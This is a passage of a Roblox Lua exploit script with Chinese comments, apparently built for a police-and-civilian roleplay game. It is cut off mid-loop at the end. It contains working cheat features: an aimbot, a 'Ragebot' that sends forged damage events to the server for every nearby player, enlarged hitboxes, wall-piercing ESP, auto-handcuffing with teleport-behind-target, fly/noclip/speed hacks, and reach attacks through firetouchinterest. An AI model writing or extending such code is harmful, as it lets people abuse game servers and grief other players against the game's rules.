	AimFOV.Visible = AimConfig.enabled and AimConfig.showFov
	local gap, size = 5, 15
	AimCrosshair.Top.From = Vector2.new(center.X, center.Y - gap)
	AimCrosshair.Top.To = Vector2.new(center.X, center.Y - gap - size)
	AimCrosshair.Bottom.From = Vector2.new(center.X, center.Y + gap)
	AimCrosshair.Bottom.To = Vector2.new(center.X, center.Y + gap + size)
	AimCrosshair.Left.From = Vector2.new(center.X - gap, center.Y)
	AimCrosshair.Left.To = Vector2.new(center.X - gap - size, center.Y)
	AimCrosshair.Right.From = Vector2.new(center.X + gap, center.Y)
	AimCrosshair.Right.To = Vector2.new(center.X + gap + size, center.Y)
	AimCrosshair.Center.From = Vector2.new(center.X - 2, center.Y)
	AimCrosshair.Center.To = Vector2.new(center.X + 2, center.Y)
	for _, line in pairs(AimCrosshair) do
		line.Color = color
		line.Visible = AimConfig.showCrosshair
	end
	AimTracer.Visible = false
	if AimConfig.enabled then
		local target = getBestAimTarget()
		if target then
			if AimConfig.showTracer then
				AimTracer.From = center
				AimTracer.To = Vector2.new(target.screen.X, target.screen.Y)
				AimTracer.Color = color
				AimTracer.Thickness = 2
				AimTracer.Transparency = 0.5
				AimTracer.Visible = true
			end
			local targetPos = target.part.Position
			if AimConfig.prediction then
				targetPos = targetPos + target.part.AssemblyLinearVelocity * dt * 1.5
			end
			local targetCF = CFrame.new(camera.CFrame.Position, targetPos)
			camera.CFrame = AimConfig.smoothness >= 1 and targetCF or camera.CFrame:Lerp(targetCF, AimConfig.smoothness)
		end
	end
end)

-- ============================================================
-- 【Ragebot】攻击距离 / 间隔 / 部位 / 职业 / 墙壁 / 活体 / 战斗 / 锁定警民 / 弹道显示
-- ============================================================
local RageConfig = {
	enabled = false,
	range = 150,
	interval = 0.05,
	bodyPart = "Head",
	jobCheck = false,
	wallCheck = false,
	aliveCheck = false,
	combatCheck = false,
	policeLock = false,
	civilianLock = false,
	beam = false,
}
local RageBodyParts = {
	["头部"] = "Head", ["躯干"] = "Torso", ["左臂"] = "LeftArm",
	["右臂"] = "RightArm", ["左腿"] = "LeftLeg", ["右腿"] = "RightLeg",
}

local function EquipWeapon()
	local character, humanoid = GetCharacter(LocalPlayer)
	if not character or not humanoid then return end
	local current = character:FindFirstChildOfClass("Tool")
	if current then return current end
	local backpack = LocalPlayer:FindFirstChild("Backpack")
	if not backpack then return end
	for _, item in ipairs(backpack:GetChildren()) do
		if item:IsA("Tool") then
			humanoid:EquipTool(item)
			task.wait(0.1)
			return character:FindFirstChildOfClass("Tool")
		end
	end
end

local function createBeam(startPos, endPos)
	local p1 = Instance.new("Part")
	local p2 = Instance.new("Part")
	for _, p in ipairs({ p1, p2 }) do
		p.Anchored = true
		p.CanCollide = false
		p.Transparency = 1
		p.Size = Vector3.new(0.1, 0.1, 0.1)
		p.Parent = Workspace
	end
	p1.Position = startPos
	p2.Position = endPos
	local a1 = Instance.new("Attachment", p1)
	local a2 = Instance.new("Attachment", p2)
	local beam = Instance.new("Beam", p1)
	beam.Attachment0 = a1
	beam.Attachment1 = a2
	beam.Width0 = 0.15
	beam.Width1 = 0.15
	beam.Color = ColorSequence.new(Color3.fromRGB(180, 200, 255))
	task.delay(0.8, function()
		pcall(function() p1:Destroy(); p2:Destroy() end)
	end)
end

task.spawn(function()
	while true do
		if RageConfig.enabled and PlayerEvent then
			local _, _, myRoot = GetCharacter(LocalPlayer)
			if myRoot then
				EquipWeapon()
				local myPos = myRoot.Position
				local myJob = GetPlayerJob(LocalPlayer)
				for _, player in ipairs(Players:GetPlayers()) do
					if player ~= LocalPlayer and targetAllowed(player, RageConfig.policeLock, RageConfig.civilianLock) and inCombat(player, RageConfig.combatCheck) then
						local char, hum, root = GetCharacter(player)
						if char and hum and root and hum.Health > 0 then
							local sameJob = RageConfig.jobCheck and GetPlayerJob(player) == myJob
							if not sameJob and (root.Position - myPos).Magnitude <= RageConfig.range then
								local blocked = false
								if RageConfig.wallCheck then
									local params = RaycastParams.new()
									params.FilterDescendantsInstances = { LocalPlayer.Character, Workspace.CurrentCamera }
									params.FilterType = Enum.RaycastFilterType.Exclude
									local hit = Workspace:Raycast(Workspace.CurrentCamera.CFrame.Position, root.Position - Workspace.CurrentCamera.CFrame.Position, params)
									blocked = hit and not hit.Instance:IsDescendantOf(char)
								end
								if not blocked then
									pcall(function()
										PlayerEvent:FireServer("damage", {
										bodyParts = { { RageConfig.bodyPart, 1 } },
										shotCode = { myPos, (root.Position - myPos).Unit },
										pos = root.Position,
										target = player,
										damageFactor = 1.5,
										bulletProofTool = false,
									})
										if RageConfig.beam then createBeam(myPos, root.Position) end
									end)
								end
							end
						end
					end
				end
			end
		end
		task.wait(RageConfig.interval)
	end
end)

-- ============================================================
-- 【范围 Hitbox】大小 / 透明度 / 颜色 / 材质 / NPC / 队伍 / 尸体 / 轮廓 / 碰撞 / 发光 / 脉动
-- ============================================================
local HitboxConfig = {
	active = false,
	size = 10,
	transparency = 0.7,
	teamCheck = false,
	color = "红色",
	material = "Neon",
	rainbow = false,
	checkCorpses = false,
	outline = false,
	collision = false,
	glow = false,
	pulse = false,
	affectNPC = false,
}
local hitboxOriginal = {}

local function resetHitbox(char)
	local root = char and char:FindFirstChild("HumanoidRootPart")
	if not root then return end
	local orig = hitboxOriginal[root]
	if orig then
		root.Size = orig.Size
		root.Transparency = orig.Transparency
		root.Material = orig.Material
		root.CanCollide = orig.CanCollide
		root.Color = orig.Color
	end
	local h = root:FindFirstChild("PY_HitboxHighlight")
	if h then h:Destroy() end
	local l = root:FindFirstChild("PY_HitboxLight")
	if l then l:Destroy() end
end

local function applyHitbox(char)
	local root = char and char:FindFirstChild("HumanoidRootPart")
	if not root then return end
	if not hitboxOriginal[root] then
		hitboxOriginal[root] = {
			Size = root.Size, Transparency = root.Transparency, Material = root.Material,
			CanCollide = root.CanCollide, Color = root.Color,
		}
	end
	if not HitboxConfig.active then resetHitbox(char); return end
	local hum = char:FindFirstChildOfClass("Humanoid")
	if HitboxConfig.checkCorpses and hum and hum.Health <= 0 then resetHitbox(char); return end
	local size = HitboxConfig.size
	if HitboxConfig.pulse then size = size * (math.sin(tick() * 2) * 0.2 + 1) end
	root.Size = Vector3.new(size, size, size)
	root.Transparency = HitboxConfig.transparency
	root.Material = Enum.Material[HitboxConfig.material] or Enum.Material.Neon
	root.CanCollide = HitboxConfig.collision
	root.Color = HitboxConfig.rainbow and GetRainbowColor(5) or GetColor(HitboxConfig.color)
	if HitboxConfig.outline then
		local hl = root:FindFirstChild("PY_HitboxHighlight") or Instance.new("Highlight")
		hl.Name = "PY_HitboxHighlight"
		hl.FillTransparency = 1
		hl.OutlineColor = root.Color
		hl.OutlineTransparency = HitboxConfig.transparency
		hl.Parent = root
	else
		local hl = root:FindFirstChild("PY_HitboxHighlight")
		if hl then hl:Destroy() end
	end
	if HitboxConfig.glow then
		local light = root:FindFirstChild("PY_HitboxLight") or Instance.new("PointLight")
		light.Name = "PY_HitboxLight"
		light.Brightness = 5
		light.Range = 15
		light.Color = root.Color
		light.Parent = root
	else
		local light = root:FindFirstChild("PY_HitboxLight")
		if light then light:Destroy() end
	end
end

RunService.Heartbeat:Connect(function()
	for _, player in ipairs(Players:GetPlayers()) do
		if player ~= LocalPlayer and player.Character then
			if HitboxConfig.teamCheck and LocalPlayer.Team and player.Team == LocalPlayer.Team then
				resetHitbox(player.Character)
			else
				applyHitbox(player.Character)
			end
		end
	end
	if HitboxConfig.affectNPC then
		for _, obj in ipairs(Workspace:GetDescendants()) do
			if obj:IsA("Model") and obj:FindFirstChildOfClass("Humanoid") and not Players:GetPlayerFromCharacter(obj) then
				applyHitbox(obj)
			end
		end
	end
end)

-- ============================================================
-- 【玩家 ESP】总开关 / 名字 / 距离 / 血量 / 高亮 / 追踪线 / 起点 / 队伍多选
-- ============================================================
local ESP = {
	enabled = false,
	name = true,
	distance = true,
	health = true,
	highlight = true,
	tracer = false,
	tracerOrigin = "屏幕底部",
	showFugitive = true,
	selectedTeams = {
		Chef = true, Civilian = true, Delivery = true, Farmer = true, Fire = true,
		Police = true, Medical = true, Prisoner = true, ["Road Service"] = true, Transit = true,
	},
	trackers = {},
}

-- ESP 挂载容器：优先 gethui，失败回退 CoreGui，避免被游戏 GUI 遮挡或被清理
local ESP_GUI = Instance.new("ScreenGui")
ESP_GUI.Name = "PlayerESP_GUI"
ESP_GUI.ResetOnSpawn = false
ESP_GUI.ZIndexBehavior = Enum.ZIndexBehavior.Sibling
ESP_GUI.IgnoreGuiInset = true
ESP_GUI.DisplayOrder = 100
do
	local mounted = false
	pcall(function() if gethui then ESP_GUI.Parent = gethui(); mounted = true end end)
	if not mounted or not ESP_GUI.Parent then
		pcall(function() ESP_GUI.Parent = game:GetService("CoreGui") end)
	end
	if not ESP_GUI.Parent then
		pcall(function() ESP_GUI.Parent = LocalPlayer:WaitForChild("PlayerGui") end)
	end
end
local TeamNames = {
	Chef = "厨师", Civilian = "平民", Delivery = "配送员", Farmer = "农民", Fire = "消防员",
	Police = "警察", Medical = "医护人员", Prisoner = "囚犯",
	["Road Service"] = "道路服务", Transit = "交通",
}
local TeamColors = {
	Chef = Color3.fromRGB(255, 200, 0), Civilian = Color3.fromRGB(100, 200, 255),
	Delivery = Color3.fromRGB(255, 150, 50), Farmer = Color3.fromRGB(50, 200, 50),
	Fire = Color3.fromRGB(255, 50, 50), Police = Color3.fromRGB(50, 100, 255),
	Medical = Color3.fromRGB(255, 50, 255), Prisoner = Color3.fromRGB(255, 150, 150),
	["Road Service"] = Color3.fromRGB(255, 255, 100), Transit = Color3.fromRGB(100, 255, 255),
}

local function isFugitive(player)
	return player.Team and player.Team.Name == "Civilian" and (player:GetAttribute("CombatMode") or player:GetAttribute("Pursuit"))
end

local function espAllowed(player)
	if not ESP.enabled or player == LocalPlayer or not player.Character then return false end
	if ESP.showFugitive and isFugitive(player) then return true end
	local team = player.Team and player.Team.Name
	return team and ESP.selectedTeams[team] == true
end

local function removeESP(player)
	local t = ESP.trackers[player]
	if not t then return end
	for _, obj in pairs(t) do
		pcall(function()
			if typeof(obj) == "RBXScriptConnection" then obj:Disconnect()
			elseif typeof(obj) == "Instance" then obj:Destroy()
			elseif type(obj) == "userdata" and obj.Remove then obj:Remove() end
		end)
	end
	ESP.trackers[player] = nil
end

local function createESP(player)
	removeESP(player)
	if not espAllowed(player) then return end
	local char = player.Character
	local root = char and (char:FindFirstChild("HumanoidRootPart") or char:FindFirstChild("Torso") or char:FindFirstChild("UpperTorso"))
	if not root then return end
	local bill = Instance.new("BillboardGui")
	bill.Name = "PlayerESP_" .. player.Name
	bill.AlwaysOnTop = true
	bill.Size = UDim2.new(4, 0, 4, 0)
	bill.StudsOffset = Vector3.new(0, 3, 0)
	bill.Adornee = root
	bill.Parent = ESP_GUI
	local frame = Instance.new("Frame")
	frame.BackgroundTransparency = 1
	frame.Size = UDim2.fromScale(1, 1)
	frame.Parent = bill
	local name = Instance.new("TextLabel")
	name.Size = UDim2.new(1, 0, 0.5, 0)
	name.BackgroundTransparency = 1
	name.Font = Enum.Font.SourceSansBold
	name.TextSize = 14
	name.TextStrokeTransparency = 0.5
	name.Parent = frame
	local info = Instance.new("TextLabel")
	info.Size = UDim2.new(1, 0, 0.5, 0)
	info.Position = UDim2.new(0, 0, 0.5, 0)
	info.BackgroundTransparency = 1
	info.Font = Enum.Font.SourceSans
	info.TextSize = 12
	info.TextStrokeTransparency = 0.5
	info.Parent = frame
	local highlight = Instance.new("Highlight")
	highlight.Name = "PlayerESP_Highlight"
	highlight.Adornee = char
	highlight.FillTransparency = 0.7
	highlight.OutlineTransparency = 0
	highlight.Parent = ESP_GUI
	local tracer = Drawing.new("Line")
	tracer.Thickness = 1
	tracer.Transparency = 0.5
	tracer.Visible = false
	local update = RunService.Heartbeat:Connect(function()
		local curChar = player.Character
		local curRoot = curChar and curChar:FindFirstChild("HumanoidRootPart")
		if not espAllowed(player) or not curChar or not curRoot or not curRoot.Parent then
			tracer.Visible = false
			if bill.Parent then bill.Enabled = false end
			return
		end
		if root ~= curRoot then
			root = curRoot
			char = curChar
			bill.Adornee = root
			highlight.Adornee = char
		end
		bill.Enabled = true
		local fug = ESP.showFugitive and isFugitive(player)
		local team = player.Team and player.Team.Name
		local color = fug and Color3.fromRGB(255, 0, 0) or TeamColors[team] or Color3.fromRGB(0, 255, 0)
		local teamName = fug and "逃犯" or TeamNames[team] or (team or "未知")
		name.Text = "[" .. teamName .. "] " .. player.Name
		name.TextColor3 = color
		name.Visible = ESP.name
		highlight.FillColor = color
		highlight.OutlineColor = color
		highlight.Enabled = ESP.highlight
		local _, hum = GetCharacter(player)
		local _, _, myRoot = GetCharacter(LocalPlayer)
		local parts = {}
		if ESP.distance and myRoot then
			table.insert(parts, string.format("%.1f", (myRoot.Position - root.Position).Magnitude))
		end
		if ESP.health and hum then
			table.insert(parts, tostring(math.floor(hum.Health)))
		end
		info.Text = #parts > 0 and ("[" .. table.concat(parts, "/") .. "]") or ""
		info.TextColor3 = color
		info.Visible = ESP.distance or ESP.health
		local cam = Workspace.CurrentCamera
		if ESP.tracer and cam then
			local screen, onScreen = cam:WorldToViewportPoint(root.Position)
			if onScreen then
				local vp = cam.ViewportSize
				if ESP.tracerOrigin == "屏幕中心" then
					tracer.From = Vector2.new(vp.X / 2, vp.Y / 2)
				elseif ESP.tracerOrigin == "屏幕顶部" then
					tracer.From = Vector2.new(vp.X / 2, 0)
				else
					tracer.From = Vector2.new(vp.X / 2, vp.Y)
				end
				tracer.To = Vector2.new(screen.X, screen.Y)
				tracer.Color = color
				tracer.Visible = true
			else
				tracer.Visible = false
			end
		else
			tracer.Visible = false
		end
	end)
	ESP.trackers[player] = { bill = bill, highlight = highlight, tracer = tracer, update = update }
end

local function refreshESP()
	for player in pairs(ESP.trackers) do
		if not espAllowed(player) then removeESP(player) end
	end
	if ESP.enabled then
		for _, player in ipairs(Players:GetPlayers()) do
			if player ~= LocalPlayer and espAllowed(player) and not ESP.trackers[player] then
				createESP(player)
			end
		end
	end
end

Players.PlayerAdded:Connect(function(player)
	player.CharacterAdded:Connect(function()
		task.wait(0.5)
		if ESP.enabled then createESP(player) end
	end)
end)
Players.PlayerRemoving:Connect(removeESP)
RunService.Heartbeat:Connect(function()
	if ESP.enabled then refreshESP() end
end)

-- ============================================================
-- 【自动铐】【自动传送】范围 / 间隔 / 战斗检测；传送贴最近通缉平民背后
-- ============================================================
local PoliceConfig = {
	range = 200,
	delay = 0.5,
	combatCheck = false,
	teleport = false,
}
local autoCuffThread
local function startAutoCuff()
	if autoCuffThread then return end
	autoCuffThread = task.spawn(function()
		while State.autoCuff do
			local _, _, myRoot = GetCharacter(LocalPlayer)
			if myRoot and PlayerFunc then
				for _, player in ipairs(Players:GetPlayers()) do
					if player ~= LocalPlayer and IsAlive(player) and inCombat(player, PoliceConfig.combatCheck) then
						local _, _, root = GetCharacter(player)
						if root and (root.Position - myRoot.Position).Magnitude <= PoliceConfig.range then
							pcall(function() PlayerFunc:InvokeServer("handcuff", player, false) end)
						end
					end
				end
				if PoliceConfig.teleport then
					local nearest, nearestDist
					for _, player in ipairs(Players:GetPlayers()) do
						if player ~= LocalPlayer and player.Team and player.Team.Name == "Civilian" and (player:GetAttribute("WantedLevel") or 0) > 0 then
							local _, _, root = GetCharacter(player)
							if root then
								local d = (root.Position - myRoot.Position).Magnitude
								if d <= PoliceConfig.range and (not nearestDist or d < nearestDist) then
									nearest, nearestDist = player, d
								end
							end
						end
					end
					if nearest then
						local _, _, targetRoot = GetCharacter(nearest)
						if targetRoot then
							myRoot.CFrame = CFrame.new(targetRoot.Position - targetRoot.CFrame.LookVector * 3)
						end
					end
				end
			end
			task.wait(PoliceConfig.delay)
		end
		autoCuffThread = nil
	end)
end

-- ============================================================
-- 【玩家移动配置】走路 / 跳跃 / 无限跳 / 飞行 / 穿墙 / 飞车
-- ============================================================
local PlayerConfig = {
	walkEnabled = false,
	walkSpeed = 200,
	jumpEnabled = false,
	jumpPower = 50,
	jumpMultiplier = 1,
	infiniteJump = false,
	flyEnabled = false,
	flySpeed = 30,
	flyMode = "传送",
	noclip = false,
}
local PlayerRuntime = {
	walkConn = nil, jumpConn = nil, flyConn = nil,
	bodyVelocity = nil, bodyGyro = nil, noclipConn = nil, collisionCache = {},
}
local PlayerControls = nil
pcall(function()
	PlayerControls = require(LocalPlayer.PlayerScripts:WaitForChild("PlayerModule")):GetControls()
end)

-- 【走路加速】【走路速度】心跳写 WalkSpeed
local function stopWalkLoop()
	if PlayerRuntime.walkConn then
		PlayerRuntime.walkConn:Disconnect()
		PlayerRuntime.walkConn = nil
	end
end
local function startWalkLoop()
	stopWalkLoop()
	if not PlayerConfig.walkEnabled then return end
	PlayerRuntime.walkConn = RunService.Heartbeat:Connect(function()
		local _, hum = GetCharacter(LocalPlayer)
		if hum and PlayerConfig.walkEnabled then
			hum.WalkSpeed = PlayerConfig.walkSpeed
		end
	end)
end

local function isGrounded(hum)
	if not hum then return false end
	local state = hum:GetState()
	return state == Enum.HumanoidStateType.Landed or state == Enum.HumanoidStateType.Running or state == Enum.HumanoidStateType.RunningNoPhysics
end

-- 【跳跃高度】【跳跃倍数】【无限跳跃】JumpRequest 抬升根部件
local function stopJumpHandler()
	if PlayerRuntime.jumpConn then
		PlayerRuntime.jumpConn:Disconnect()
		PlayerRuntime.jumpConn = nil
	end
end
local function startJumpHandler()
	stopJumpHandler()
	if not PlayerConfig.jumpEnabled then return end
	PlayerRuntime.jumpConn = UserInputService.JumpRequest:Connect(function()
		if not PlayerConfig.jumpEnabled then return end
		local _, hum, root = GetCharacter(LocalPlayer)
		if not hum or not root or hum.Health <= 0 then return end
		if not PlayerConfig.infiniteJump and not isGrounded(hum) then return end
		local height = PlayerConfig.jumpPower * PlayerConfig.jumpMultiplier * 0.1
		root.CFrame = root.CFrame + Vector3.new(0, height, 0)
	end)
end

-- 【飞行】物理模式清理
local function clearPhysicalFly()
	if PlayerRuntime.flyConn then PlayerRuntime.flyConn:Disconnect(); PlayerRuntime.flyConn = nil end
	if PlayerRuntime.bodyVelocity then PlayerRuntime.bodyVelocity:Destroy(); PlayerRuntime.bodyVelocity = nil end
	if PlayerRuntime.bodyGyro then PlayerRuntime.bodyGyro:Destroy(); PlayerRuntime.bodyGyro = nil end
	local _, hum = GetCharacter(LocalPlayer)
	if hum then hum.PlatformStand = false; hum.AutoRotate = true end
end

-- 【飞行】传送模式清理
local function clearWarpFly()
	if PlayerRuntime.flyConn then PlayerRuntime.flyConn:Disconnect(); PlayerRuntime.flyConn = nil end
	local _, hum = GetCharacter(LocalPlayer)
	if hum then hum.AutoRotate = true end
end

local function stopPlayerFly()
	clearPhysicalFly()
	clearWarpFly()
	PlayerConfig.flyEnabled = false
end

-- 【飞行-传送模式】CFrame 增量位移，空格升 / 左 Ctrl 降
local function startWarpFly()
	clearPhysicalFly()
	clearWarpFly()
	local _, hum, root = GetCharacter(LocalPlayer)
	if not root or not hum then return end
	PlayerConfig.flyEnabled = true
	hum.AutoRotate = false
	PlayerRuntime.flyConn = RunService.RenderStepped:Connect(function(dt)
		if not PlayerConfig.flyEnabled or PlayerConfig.flyMode ~= "传送" then return end
		local _, currentHum, currentRoot = GetCharacter(LocalPlayer)
		local cam = Workspace.CurrentCamera
		if not currentRoot or not currentHum or not cam then return end
		local move = PlayerControls and PlayerControls:GetMoveVector() or Vector3.zero
		local direction = cam.CFrame.LookVector * -move.Z + cam.CFrame.RightVector * move.X
		local vertical = 0
		if UserInputService:IsKeyDown(Enum.KeyCode.Space) then vertical = 1
		elseif UserInputService:IsKeyDown(Enum.KeyCode.LeftControl) then vertical = -1 end
		local delta = (direction + Vector3.new(0, vertical, 0)) * PlayerConfig.flySpeed * dt
		currentRoot.CFrame = currentRoot.CFrame + delta
		currentRoot.AssemblyLinearVelocity = Vector3.zero
		currentRoot.AssemblyAngularVelocity = Vector3.zero
		currentHum:ChangeState(Enum.HumanoidStateType.Climbing)
	end)
end

-- 【飞行-物理模式】BodyVelocity + BodyGyro 跟随相机
local function startPhysicalFly()
	clearWarpFly()
	clearPhysicalFly()
	local _, hum, root = GetCharacter(LocalPlayer)
	if not root or not hum then return end
	PlayerConfig.flyEnabled = true
	local bv = Instance.new("BodyVelocity")
	bv.Name = "PYPlayerFlyVelocity"
	bv.MaxForce = Vector3.new(9e9, 9e9, 9e9)
	bv.Velocity = Vector3.zero
	bv.Parent = root
	PlayerRuntime.bodyVelocity = bv
	local bg = Instance.new("BodyGyro")
	bg.Name = "PYPlayerFlyGyro"
	bg.MaxTorque = Vector3.new(9e9, 9e9, 9e9)
	bg.P = 9e4
	bg.Parent = root
	PlayerRuntime.bodyGyro = bg
	hum.PlatformStand = true
	hum.AutoRotate = false
	PlayerRuntime.flyConn = RunService.RenderStepped:Connect(function()
		if not PlayerConfig.flyEnabled or PlayerConfig.flyMode ~= "物理" then return end
		local _, currentHum, currentRoot = GetCharacter(LocalPlayer)
		local cam = Workspace.CurrentCamera
		if not currentRoot or not currentHum or not cam then return end
		if PlayerRuntime.bodyVelocity and PlayerRuntime.bodyGyro then
			local move = PlayerControls and PlayerControls:GetMoveVector() or Vector3.zero
			local direction = cam.CFrame.LookVector * -move.Z + cam.CFrame.RightVector * move.X
			local vertical = 0
			if UserInputService:IsKeyDown(Enum.KeyCode.Space) then vertical = 1
			elseif UserInputService:IsKeyDown(Enum.KeyCode.LeftControl) then vertical = -1 end
			PlayerRuntime.bodyVelocity.Velocity = (direction + Vector3.new(0, vertical, 0)) * PlayerConfig.flySpeed
			PlayerRuntime.bodyGyro.CFrame = cam.CFrame
		end
	end)
end

local function startPlayerFly()
	if PlayerConfig.flyMode == "物理" then startPhysicalFly() else startWarpFly() end
end

-- 【穿墙】关闭角色部件 CanCollide，重启生恢复
local function restoreNoclip()
	for part, old in pairs(PlayerRuntime.collisionCache) do
		if part and part.Parent then
			pcall(function() part.CanCollide = old end)
		end
	end
	PlayerRuntime.collisionCache = {}
end
local function stopNoclip()
	if PlayerRuntime.noclipConn then PlayerRuntime.noclipConn:Disconnect(); PlayerRuntime.noclipConn = nil end
	restoreNoclip()
end
local function startNoclip()
	stopNoclip()
	if not PlayerConfig.noclip then return end
	PlayerRuntime.noclipConn = RunService.Stepped:Connect(function()
		if not PlayerConfig.noclip then return end
		local char = LocalPlayer.Character
		if not char then return end
		for _, part in ipairs(char:GetDescendants()) do
			if part:IsA("BasePart") then
				if PlayerRuntime.collisionCache[part] == nil then
					PlayerRuntime.collisionCache[part] = part.CanCollide
				end
				part.CanCollide = false
			end
		end
	end)
end

LocalPlayer.CharacterAdded:Connect(function()
	task.wait(0.5)
	PlayerRuntime.collisionCache = {}
	if PlayerConfig.walkEnabled then startWalkLoop() end
	if PlayerConfig.jumpEnabled then startJumpHandler() end
	if PlayerConfig.noclip then startNoclip() end
	if PlayerConfig.flyEnabled then
		local mode = PlayerConfig.flyMode
		PlayerConfig.flyEnabled = false
		task.wait(0.2)
		PlayerConfig.flyMode = mode
		startPlayerFly()
	end
end)

-- 【飞车】车载具 BodyVelocity + BodyGyro 朝相机方向飞行
local VehicleFly = { active = false, speed = 50, bv = nil, bg = nil, conn = nil }
local function stopVehicleFly()
	VehicleFly.active = false
	if VehicleFly.conn then VehicleFly.conn:Disconnect(); VehicleFly.conn = nil end
	if VehicleFly.bv then VehicleFly.bv:Destroy(); VehicleFly.bv = nil end
	if VehicleFly.bg then VehicleFly.bg:Destroy(); VehicleFly.bg = nil end
end
local function startVehicleFly()
	local _, _, root = GetCharacter(LocalPlayer)
	if not root then return end
	stopVehicleFly()
	VehicleFly.active = true
	VehicleFly.bv = Instance.new("BodyVelocity")
	VehicleFly.bv.MaxForce = Vector3.new(math.huge, math.huge, math.huge)
	VehicleFly.bv.Parent = root
	VehicleFly.bg = Instance.new("BodyGyro")
	VehicleFly.bg.MaxTorque = Vector3.new(math.huge, math.huge, math.huge)
	VehicleFly.bg.Parent = root
	VehicleFly.conn = RunService.Heartbeat:Connect(function()
		local cam = Workspace.CurrentCamera
		if VehicleFly.active and cam and VehicleFly.bv and VehicleFly.bg then
			VehicleFly.bg.CFrame = cam.CFrame
			VehicleFly.bv.Velocity = cam.CFrame.LookVector * VehicleFly.speed
		end
	end)
end

-- ============================================================
-- 【爆胎】移植自 tjgu(1).lua：识别车轮部件，爆破（冒烟 / 着火 / 音效 / 断关节）
-- ============================================================
local TireConfig = { radius = 250 }

local function isTirePart(p)
	if not p:IsA("BasePart") then return false end
	local n = string.lower(p.Name)
	return n:find("wheel") or n:find("tire") or n:find("tyre") or n:find("rim") or n:find("suspension")
end

local function explodeTire(part)
	pcall(function() part:SetNetworkOwner(LocalPlayer) end)
	local smoke = Instance.new("Smoke")
	smoke.Size = 6; smoke.Opacity = 1; smoke.RiseVelocity = 12
	smoke.Color = Color3.fromRGB(40, 40, 40); smoke.Parent = part
	task.delay(6, function() if smoke then smoke:Destroy() end end)
	local fire = Instance.new("Fire")
	fire.Size = 4; fire.Heat = 8; fire.Color = Color3.fromRGB(255, 120, 40); fire.Parent = part
	task.delay(4, function() if fire then fire:Destroy() end end)
	local snd = Instance.new("Sound")
	snd.SoundId = "rbxassetid://9118823103"
	snd.Volume = 2; snd.RollOffMaxDistance = 300; snd.Parent = part; snd:Play()
	task.delay(3, function() if snd then snd:Destroy() end end)
	pcall(function() part:BreakJoints() end)
	pcall(function() part.CanCollide = false; part.Transparency = 0.7 end)
end

local function blowTires(radius)
	radius = radius or TireConfig.radius
	local _, _, root = GetCharacter(LocalPlayer)
	local n = 0
	for _, p in ipairs(Workspace:GetDescendants()) do
		if isTirePart(p) then
			local okRange = true
			if root then okRange = (p.Position - root.Position).Magnitude <= radius end
			if okRange then explodeTire(p); n = n + 1 end
		end
	end
	return n
end

-- ============================================================
-- 【范围攻击 Reach】盒子检测 + firetouchinterest；攻击玩家 / NPC / 队伍检查（来自 NF 完整版）
-- ============================================================
local reachConfig = { Targets = { Players = true, NPCs = false }, TeamCheck = false, Range = 10, Reach = false }

local npcModels = {}
local function isNPC(model)
	return model:IsA("Model") and model.Parent and model.Parent:IsA("Model")
end
Workspace.DescendantRemoving:Connect(function(instance)
	if isNPC(instance) then npcModels[instance.Parent] = nil end
end)

local function getTargets(includePlayers, includeNPCs, teamCheck)
	local targets = {}
	if includePlayers then
		for _, player in ipairs(Players:GetPlayers()) do
			if player ~= LocalPlayer and player.Character then
				local skip = false
				if teamCheck then
					local okTeam, sameTeam = pcall(function() return player.Team == LocalPlayer.Team end)
					if okTeam and sameTeam then skip = true end
				end
				if not skip then table.insert(targets, player.Character) end
			end
		end
	end
	if includeNPCs then
		for model, _ in pairs(npcModels) do
			if model ~= LocalPlayer.Character then table.insert(targets, model) end
		end
	end
	return targets
end

local reachOverlapParams = OverlapParams.new()
reachOverlapParams.FilterType = Enum.RaycastFilterType.Blacklist
local reachLoopStarted = false
local function startReachLoop()
	if reachLoopStarted then return end
	reachLoopStarted = true
	task.spawn(function()
		while reachConfig.Reach do
			local character, _, root = GetCharacter(LocalPlayer)
			if character and root then
				reachOverlapParams.FilterDescendantsInstances = { character }
				local tool = character:FindFirstChildWhichIsA("Tool")
				local touchTransmitter = tool and tool:FindFirstChildWhichIsA("TouchTransmitter", true)
				if touchTransmitter then
					for _, target in ipairs(getTargets(reachConfig.Targets.Players, reachConfig.Targets.NPCs, reachConfig.TeamCheck)) do
						local torso = target:FindFirstChild("HumanoidRootPart") or target:FindFirstChild("Torso")
						if torso and (torso.Position - root.Position).Magnitude <= reachConfig.Range then
							local parts = Workspace:GetPartBoundsInBox(torso.CFrame, torso.Size + Vector3.new(reachConfig.Reach, reachConfig.Reach, reachConfig.Reach), reachOverlapParams)
							for _, part in ipairs(parts) do
								if part:IsDescendantOf(target) then
									pcall(function() firetouchinterest(touchTransmitter.Parent, part, 0) end)
									pcall(function() firetouchinterest(touchTransmitter.Parent, part, 1) end)
								end
							end
						end
					end
				end
			end
			task.wait(0.1)
		end
		reachLoopStarted = false
	end)
end
State._startReachLoop = startReachLoop

local reachOverlapParams = OverlapParams.new()
reachOverlapParams.FilterType = Enum.RaycastFilterType.Blacklist

-- ============================================================
-- 【医疗护送】自动治疗 / 护送 / 循环传送残血倒地玩家（移植自 eb.lua）
-- ============================================================
local MedicalConfig = {
	Heal = false,          -- 自动治疗
	HealRadius = 30,       -- 治疗范围
	Escort = false,        -- 自动点护送
	LoopLow = false,       -- 循环传送血量低于 100 的玩家
	LoopDead = false,      -- 循环传送血量 0 的玩家
	SkipPolice = false,    -- 不传送警察队伍
	SkipCivilian = false,  -- 不传送平民队伍
	NearOnly = false,      -- 只传送附近的玩家
	NearDist = 25,         -- 附近距离
}

local function getPlayerFunc()
	local remote = ReplicatedStorage:FindFirstChild("Remote")
	return remote and remote:FindFirstChild("PlayerFunc")
end

-- 触发角色身上所有提示词（治疗 / 护送用）
local function fireAllPrompts(character)
	if not character then return end
	for _, obj in ipairs(character:GetDescendants()) do
		if obj:IsA("ProximityPrompt") then
			pcall(function() obj.HoldDuration = 0 end)
			if fireproximityprompt then
				pcall(function() fireproximityprompt(obj, 0) end)
			end
		end
	end
end

-- 队伍是否被跳过（警察 / 平民）
local function medicalSkip(player)
	if not (MedicalConfig.SkipPolice or MedicalConfig.SkipCivilian) then return false end
	local ok, teamName = pcall(function() return player.Team and player.Team.Name or "" end)
	if not ok then return false end
	local lower = string.lower(tostring(teamName))
	if MedicalConfig.SkipPolice and (string.find(lower, "police") or string.find(lower, "cop") or string.find(lower, "sheriff") or string.find(lower, "警察")) then
		return true
	end
	if MedicalConfig.SkipCivilian and (string.find(lower, "civilian") or string.find(lower, "citizen") or string.find(lower, "平民")) then
		return true
	end
	return false
end

task.spawn(function()
	while true do
